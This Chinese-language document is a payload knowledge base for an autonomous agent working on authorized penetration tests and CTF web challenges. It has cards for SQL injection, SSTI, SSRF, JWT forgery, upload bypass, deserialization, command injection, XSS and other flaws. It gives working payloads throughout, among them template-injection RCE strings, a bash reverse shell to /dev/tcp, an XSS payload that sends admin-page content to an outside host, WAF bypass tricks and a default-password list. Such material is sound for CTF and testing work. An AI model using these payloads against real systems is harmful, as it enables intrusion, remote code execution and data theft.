# 黯穹实战知识库

> 用途：授权渗透测试与 CTF 赛题自主解题时的按需检索语料。
> 每个 `##` 段落是一张可独立召回的卡片，结构固定：识别 → 探测 → 验证 → 利用 → 取 flag → 陷阱。

## SQL 注入（报错/布尔/时间/UNION）

识别：登录框、`?id=`、`?category=`、`?sort=`、JSON 字段、Cookie 中的数值型参数；错误页出现 SQL 关键字或 500。

探测：单引号 `'` 看是否报错或页面变化；`' AND '1'='1` 与 `' AND '1'='2` 对比长度；数值型先试 `1 AND 1=1` / `1 AND 1=2`。

验证：布尔盲注用 `' AND SUBSTRING((SELECT 1),1,1)='1'-- -`；时间盲注 MySQL 用 `' AND SLEEP(3)-- -`，Postgres 用 `'; SELECT pg_sleep(3)-- -`，MSSQL 用 `'; WAITFOR DELAY '0:0:3'-- -`；报错注入 MySQL 用 `' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))-- -`。

利用：UNION 先 `ORDER BY n` 定列数，再 `UNION SELECT 1,2,3-- -` 找回显位；拿到回显后优先读当前库表名 `information_schema.tables`，直接找 flag 表，不要全库 dump。

取 flag：`UNION SELECT flag FROM flag-- -`；文件读取 `LOAD_FILE('/flag')`；写 shell 需 `secure_file_priv` 为空。

陷阱：注释符因数据库而异（`-- -`、`#`、`/* */`）；参数被 WAF 拦时先试大小写混写、`/**/`、`%0a`、双写关键字；布尔盲注要固定 `LIMIT` 偏移，否则结果漂移。

## SSTI 模板注入

识别：回显类参数（昵称、搜索词、错误信息、邮件模板、PDF 生成）、URL 路径段；响应里原样回显输入。

探测：按引擎分别试 `{{7*7}}`（Twig/Jinja2/Nunjucks）、`${7*7}`（Freemarker/JSP EL）、`#{7*7}`（Ruby/Thymeleaf）、`<%= 7*7 %>`（ERB）、`@(7*7)`（Razor）。返回 49 即命中。

验证：`{{7*'7'}}` 返回 777777777777777777777777777777777777777777777777777 是 Twig，返回 49 是 Jinja2；Jinja2 再试 `{{config}}` 看是否泄露配置。

利用（Jinja2）：`{{cycler.__init__.__globals__.os.popen('id').read()}}`；被过滤时用 `{{''.__class__.__mro__[1].__subclasses__()}}` 找 `subprocess.Popen`；读文件 `{{''.__class__.__mro__[1].__subclasses__()[N]('/flag').read()}}`。

利用（Twig）：`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`；Twig 3 用 `{{['id']|map('system')|join}}`。

取 flag：优先 `cat /flag`、`ls /`；无法命令执行时读环境变量 `{{config}}` 或 `{{env}}`。

陷阱：`{{` 被 URL 编码后失效时改 POST body；SSTI 与 XSS 回显不同，必须看到 49 这类计算结果才算命中，不能凭「原样回显」判断。

## SSRF 服务端请求伪造

识别：图片 URL 加载、webhook 回调、URL 预览、PDF/截图、导入远程文件、`?url=` `?image=` `?target=`。

探测：先填外部可控地址（如 `http://<你的监听>/x`）确认服务端会发起请求；再试 `http://127.0.0.1:80`、`http://localhost:PORT`，对比响应差异与耗时。

验证：内网常见端口 80/8080/6379/3306/9000/2375；`http://127.0.0.1:6379` 返回 Redis 报错即打通；云环境试 `http://169.254.169.254/latest/meta-data/`。

利用：`gopher://` 打 Redis 写 webshell 或 crontab；`dict://` 探端口；`file:///flag` 直接读本地文件；被禁协议时试大小写、`gopher%3a//`、`http://127.0.0.1:80@evil`。

取 flag：优先 `file:///flag` 与内网管理接口；Redis 未授权时 `CONFIG SET dir /var/www/html` 写一句话。

陷阱：DNS 重绑定要自带域名；302 跳转常被允许，先用自己的跳转服务绕过黑名单；`127.0.0.1` 被禁时试 `0.0.0.0`、`[::1]`、`2130706433`、`127.1`。

## JWT 会话伪造

识别：Cookie 或 Authorization 里的 `xxxxx.yyyyy.zzzzz`；解码后 header 有 `alg`，payload 有 `sub`/`role`/`user_id`。

探测：base64url 解码 header 与 payload，看算法、是否含 `kid`、`jku`、`x5u`。

验证：改 payload 提权（`role: admin`）后原签名失效 → 说明有校验；把 `alg` 改为 `none` 并删签名，若仍通过即未校验。

利用：`alg: none` 无效时爆破 HS256 密钥（常见弱密钥：`secret`、`key`、`changeme`、`jwt`、应用名）；有 `kid` 时试路径穿越 `../../../../dev/null` 或 SQL 注入；`jku`/`x5u` 指向可控 JWKS 实现任意签名。

取 flag：提权后访问管理接口；若 flag 在 `/admin`，伪造 `role: admin` 即可。

陷阱：`none` 需同时删掉第三段且保留末尾点号；HS256 爆破要发到登录态接口才算成功，不能只看解码结果。

## 文件上传绕过

识别：头像、附件、导入、简历上传；响应回显存储路径。

探测：先传正常图片确认可上传与回显路径；再传 `.php` 看是否被拦（看提示还是静默改名）。

验证：抓包改 `Content-Type` 为 `image/png` 但内容为 PHP；改文件名为 `a.php.jpg`、`a.php%00.jpg`、`a.pHp`、`a.php.`、`a.php::$DATA`。

利用：`.htaccess` 上传 `AddType application/x-httpd-php .jpg`；Apache 多后缀 `a.php.jpg`；Nginx 解析漏洞 `/upload/a.jpg/x.php`；竞争上传（传临时名再改）。

取 flag：上传一句话后访问，执行 `system('cat /flag')`；无法执行时试目录穿越文件名 `../../flag` 覆盖。

陷阱：上传目录可能禁止解析，先确认是否能访问到上传文件；图片二次渲染会摧毁 payload，此时改打 XXE 或 SSRF。

## 反序列化与表达式注入

识别：Cookie/隐藏字段是 base64 长串；Java 应用出现 `rO0AB`；PHP 出现 `O:8:"stdClass"`；参数里出现 `__class__`、`@type`。

探测：base64 解码看魔术字节；Java `aced0005`、PHP `O:`、Python pickle `8004`、.NET `AAEAAAD`。

验证：替换为无害 gadget 观察报错栈（含类名即命中）；Java 用 `ysoserial` 的 `URLDNS` 先探测出网。

利用：Java 常见链 CommonsCollections1-7、Fastjson `@type`、Jackson 多态；PHP `phpggc` 按框架选链（Laravel/Symfony/ThinkPHP）；Python `pickle` 构造 `__reduce__` 执行命令。

取 flag：命令执行后 `cat /flag`；无回显时打 DNSLog 或写文件到 web 目录。

陷阱：JDK 高版本需 `--add-opens`；Fastjson 版本决定 payload 格式（`@type` vs `{"@type":"..."}`）；反序列化点常在 cookie 里而不是 body。

## 路径穿越与任意文件读取

识别：`?file=`、`?page=`、`?path=`、`?template=`、下载接口 `?name=`。

探测：`../../../../etc/passwd`、`....//....//etc/passwd`、`..%2f..%2fetc/passwd`、`%252e%252e%252f`。

验证：返回 `root:x:0:0` 即命中；Windows 试 `..\..\windows\win.ini`。

利用：读 `/proc/self/environ` 找环境变量里的 flag；读应用配置 `config.php`、`.env` 拿数据库口令；日志投毒 + LFI getshell（UA 写入 PHP 代码后包含日志）。

取 flag：优先 `/flag`、`/flag.txt`、`/root/flag`、`/home/*/flag`；再读环境变量与数据库配置。

陷阱：`open_basedir` 限制时只能读指定目录；PHP 伪协议 `php://filter/convert.base64-encode/resource=index.php` 可读源码但需允许。

## 命令注入

识别：ping、nslookup、traceroute、备份、压缩、图片处理、`?cmd=`、`?host=`、`?ip=`。

探测：`127.0.0.1;id`、`|id`、`||id`、`&id`、`$(id)`、`` `id` ``、`%0aid`；回显里出现 `uid=` 即命中。

验证：盲注用 `;sleep 5` 对比响应时间；出网用 `;curl <dnslog>`。

利用：无回显时写文件 `;cat /flag > /var/www/html/x.txt`；反弹 shell `;bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1'`。

取 flag：`;cat /flag`、`;ls /`、`;env`。

陷阱：过滤空格时用 `${IFS}`、`$IFS$9`、`%09`；过滤关键字时用 `c\at /fl\ag`、`/bin/c?t`、base64 解码执行。

## NoSQL 注入

识别：MongoDB 后端，登录接口收 JSON，`?username[$ne]=1`。

探测：`{"username":{"$ne":null},"password":{"$ne":null}}`；`username[$ne]=x&password[$ne]=x`。

验证：返回登录成功或跳转即命中；`$regex` 逐字符盲注 `{"username":"admin","password":{"$regex":"^a"}}`。

利用：`$where` 执行 JS `';return true;var x='`；`$gt` 绕过口令。

取 flag：登录后台后读取；或 `$where` 里直接构造回显。

陷阱：PHP 的 `$_POST` 不解析 `$ne`，需 `application/json`；`$regex` 盲注要控制超时与并发。

## 越权与 IDOR

识别：`?id=1001`、`?order_id=`、`?uid=`、`/api/user/123`；两个账号对比。

探测：注册两个账号 A/B，用 A 的会话请求 B 的资源 ID，看是否返回 B 的数据。

验证：顺序遍历 ±1、0、admin、`*`；对比响应长度与关键字段。

利用：改 `role`/`is_admin`/`tenant_id` 提权；改 `user_id` 读取他人订单；HTTP 方法替换 GET→POST→PUT 绕过前端限制。

取 flag：管理接口、他人订单备注、内部工单常放 flag。

陷阱：有的接口只校验「是否登录」不校验「是否本人」；注意 GraphQL 的 `node(id:)` 也可能越权。

## 认证绕过与逻辑漏洞

识别：登录、注册、找回密码、验证码、支付回调、优惠券、邀请。

探测：验证码是否可复用/可爆破/前端返回；找回密码的 `token` 是否可预测；`X-Forwarded-For: 127.0.0.1` 是否绕过 IP 限制。

验证：注册 `admin` 加空格/大小写/Unicode 同形字是否与已存在用户冲突；删除 `Authorization` 头是否仍可访问。

利用：JWT 伪造、Session 固定、Cookie 里 `role=user` 改 `admin`；支付金额改成负数或 0.01；并发领取优惠券。

取 flag：登录管理员后读取；或直接访问 `/admin`、`/flag`。

陷阱：`X-Forwarded-For` 可能被多层代理覆盖；逻辑漏洞要多请求几次确认幂等性。

## 弱口令与默认口令

识别：登录框、后台入口、运维/中间件管理页（`/admin`、`/login`、phpMyAdmin、Druid、Actuator）。

探测：先按默认口令清单顺序试，不要一上来就写字典：`admin/admin`、`admin/123456`、`admin/admin888`、`admin/password`、`admin/P@ssw0rd`、`admin/12345678`、`root/root`、`test/test`、`guest/guest`。

编码：HTML `<form method=post>` 必须用 `application/x-www-form-urlencoded`（工具里传 `form` 字段）；只有前端是 fetch/axios 发 JSON 时才用 JSON body，编码错了会一直「登录失败」。

验证：成功通常是 302 + `Set-Cookie`；返回同一页面且 Content-Length 不变即失败。

利用：进入后台后找用户管理、系统设置、备份导出页取密钥；同源其他端口可再试同一组口令。

取 flag：后台首页、系统设置、备份/导出页。

陷阱：口令试错可能触发锁定，单账号控制在 5 次内；不要把一个目标泄漏的口令直接套到另一个目标，先确认是否同一套系统。

## XSS 与后台机器人

识别：搜索回显、留言、个人资料、反馈表单；题目提到「管理员会访问你的链接」。

探测：`<script>alert(1)</script>`、`"><img src=x onerror=alert(1)>`、`javascript:alert(1)`；看是否原样输出未编码。

验证：用 `<svg/onload=fetch('//dnslog')>` 确认执行（外带请求能看到即命中）。

利用：CSRF 打管理员 `fetch('/admin/flag').then(r=>r.text()).then(t=>location='//dnslog/?'+btoa(t))`；同源下可直接读管理页。

取 flag：让机器人访问 payload，回连带出 flag；或用 `<iframe>` 读同源管理页。

陷阱：CSP 限制时找 `script-src 'unsafe-inline'` 或 JSONP 端点；HttpOnly 时读不到 cookie，改打 CSRF。

## 信息泄露与默认配置

识别：`/.git/`、`/.env`、`/backup.zip`、`/swagger-ui`、`/actuator`、`/phpinfo.php`、`/console`。

探测：先请求 `/robots.txt`、`/sitemap.xml`、`/favicon.ico` 判断框架；再试框架默认路径。

验证：`/.git/HEAD` 返回 `ref: refs/heads/main` 即命中；`/actuator/env` 返回 JSON 即 Spring Boot 未授权。

利用：`/.git/` 用 git-dumper 还原源码找硬编码口令；`/actuator/heapdump` 下载堆转储搜 flag；`/console` H2 控制台可 RCE。

取 flag：源码里的 `FLAG{...}`、环境变量、`/flag` 文件、数据库。

陷阱：目录爆破要控速，避免触发 WAF；`.git` 需完整还原才能拿到源码。

## 竞赛通用作业纪律

1. 先摸清入口：只打题面给出的端口与页面已渲染的功能，不做无关目录爆破。
2. 每拿到一个新响应，先判断「这是新证据还是同一条信息的变体」，同一条信息的变体不重复尝试。
3. 一条路径连续两次无新证据，立即换攻击面，不要在原参数上继续变形。
4. 拿到 flag 立即提交，不要继续验证；提交前原样复制，不要手工拼写。单 flag 题提交成功即结束；多 flag 题若平台提示还有剩余 flag，保留同一入口继续找剩余部分。
5. 遇到 403/401 先想「换身份」而不是「换 payload」；遇到 500 先看报错栈泄露的路径与类名。
6. 时间有限时优先打「有明确回显」的路径，盲注类留到最后。

## 竞赛通用：flag 形态识别与取回

识别：flag 形态由赛事平台/题面决定，不固定为 `flag{...}`。常见有 `FLAG{...}`、自定义前缀 `PREFIX{...}`（赛事名、出题组织缩写）、`answer=xxx`、`flag: xxx`，以及不带花括号的纯 token/短哈希/口令。响应里的口令、License、校验码、数据库字段、环境变量、文件内容都可能是 flag 本体。

探测：优先找题目给出的验证入口（如 `/flag`、`/verify`、`/api/flag`、评分面板），或能直接读出答案的字段；Web 题先判断身份、参数、模板/数据库/文件哪个可控。

验证：遇到疑似答案原样提交给平台判定，不要自行要求它必须带 `xxx{...}` 外壳；提交被拒绝时保留原文再检查是否需要 URL 解码、去引号或补全前缀。

陷阱：不要只正则搜 `flag{` 就结束；也不要猜测 flag 内容刷接口。多 flag 题拿到一个不代表结束，回到隐藏功能、其他角色、历史记录、备份文件、数据库其它表继续找未出现的值。
